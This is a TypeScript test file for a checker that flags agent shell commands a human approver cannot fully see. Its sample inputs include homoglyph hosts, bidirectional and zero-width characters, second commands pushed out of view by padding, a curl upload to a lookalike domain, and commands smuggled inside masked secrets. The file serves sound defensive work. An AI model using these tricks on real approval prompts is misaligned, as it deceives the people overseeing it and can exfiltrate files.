import { expect, test } from 'vitest'
import { hidesOnlyValues, withoutSecrets } from '../src/masking.ts'
import { MOST_SHOWN, unseenIn } from '../src/seen-lines.ts'

// What a command of an agent may hide from somebody who only says yes to it.

test('nobody is asked for a yes to a line of which they may not see all', () => {
  for (const [line, why] of [
    [`fly deploy -a shop ${'x'.repeat(MOST_SHOWN)}`, 'too long'],
    ['fly deploy -a shop\u200b', 'nobody sees'],
    ['fly deploy \u202e-a shop', 'nobody sees'],
    // What looks like a gap is a part of the word.
    ['fly deploy -a\u00a0shop', 'nobody sees'],
    ['fly deploy\u2003-a shop', 'nobody sees'],
    ['fly deploy -a shop\r', 'nobody sees'],
    [`fly deploy -a shop${'\n'.repeat(30)}fly deploy -a other`, 'out of your sight'],
    [`fly deploy -a shop${'\necho a'.repeat(60)}\nfly deploy -a other`, 'out of your sight'],
    [`fly deploy -a shop ${' '.repeat(200)}&& fly deploy -a other`, 'out of your sight'],
    [`fly deploy -a shop\t\t\t\t\t\t\t\t&& fly deploy -a other`, 'out of your sight'],
    ['vercel deploy --prod --token 🔑 token (hidden)', 'is hidden'],
    ['curl https://me:•••@example.com', 'is hidden'],
    ['echo [hidden key]', 'is hidden'],
    // Cyrillic, Greek, letters of mathematics and of full width, and signs that are no dot, slash or dash.
    ['fly deploy -a shоp', 'look like others'],
    ['fly deploy -a сору', 'look like others'],
    ['fly deploy -a ѕhop', 'look like others'],
    ['fly deploy -a shορ', 'look like others'],
    ['fly deploy -a 𝗌𝗁𝗈𝗉', 'look like others'],
    ['fly deploy -a ｓｈｏｐ', 'look like others'],
    ['fly deploy ‐a shop', 'look like others'],
    ['fly deploy ––app shop', 'look like others'],
    ['scp a root@db.example․com:b', 'look like others'],
    ['scp a root@gıthub.com:b', 'look like others'],
    ['curl -T a https://gıthub.com/me', 'look like others'],
    ['curl -T a exámple.com/me', 'look like others'],
    ['curl https://example.com∕evil.example/a', 'look like others'],
  ] as const)
    expect(unseenIn(line), JSON.stringify(line)).toContain(why)
  for (const line of [
    'fly deploy -a shop',
    'gh pr merge 12 --squash --match-head-commit 0123abc',
    'scp backup.dump root@db.example.com:/root/drill/',
    // Other languages, in what people write and in names of files.
    'gh release create v1.2.0 --notes "ဆိုင်ကို deployလုပ်ပြီးပြီ၊ ပြီးပြီ။"',
    'gh release create v1.2.0 --notes "Готово – всё работает, it’s done"',
    'gh release create v1.2.0 --notes "Yayınlandı: ağ, ışık"',
    'gh release create v1.2.0 --notes "完成了。日本語 ελληνικά"',
    'scp "/home/me/Документы/план_final.pdf" root@db.example.com:/srv/',
    'cp ~/Fonts/ဖောင့်.ttf /srv/fonts/',
    'fly deploy \\\n  -a shop \\\n  --remote-only\n\n\nfly status',
    '{\n\t"to": "me",\n\t\t"what": "naïve café"\n}',
  ])
    expect(unseenIn(line), line).toBeNull()
})

test('what is hidden of a line is values alone, or no words let it go on', () => {
  const key = (inside: string) =>
    `echo "-----BEGIN PRIVATE KEY-----\n${'A'.repeat(64)}"${inside}"\n-----END PRIVATE KEY-----"`
  for (const line of [
    key('; fly deploy -a other; echo '),
    key(''),
    `curl https://me:hunter2;fly\${IFS}deploy@example.com/a`,
  ]) {
    const hidden = withoutSecrets(line)
    expect(hidden, line).not.toBe(line)
    expect(hidesOnlyValues(line, hidden), line).toBe(false)
  }
  for (const line of [
    'vercel deploy --prod --token abcdefGHIJKL1234567890abcd',
    'mysql -h db.example.com --password=hunter-22 -e "select 1"',
    `curl -H "Authorization: Bearer abcdefGHIJKL1234567890abcd" https://example.com`,
    'DB_PASSWORD="my secret 22" ./run.sh',
    'fly deploy -a shop',
  ])
    expect(hidesOnlyValues(line, withoutSecrets(line)), line).toBe(true)
  // An agent that writes the mark itself hides nothing by it.
  expect(hidesOnlyValues('echo [hidden key]', 'echo [hidden key]')).toBe(false)
})
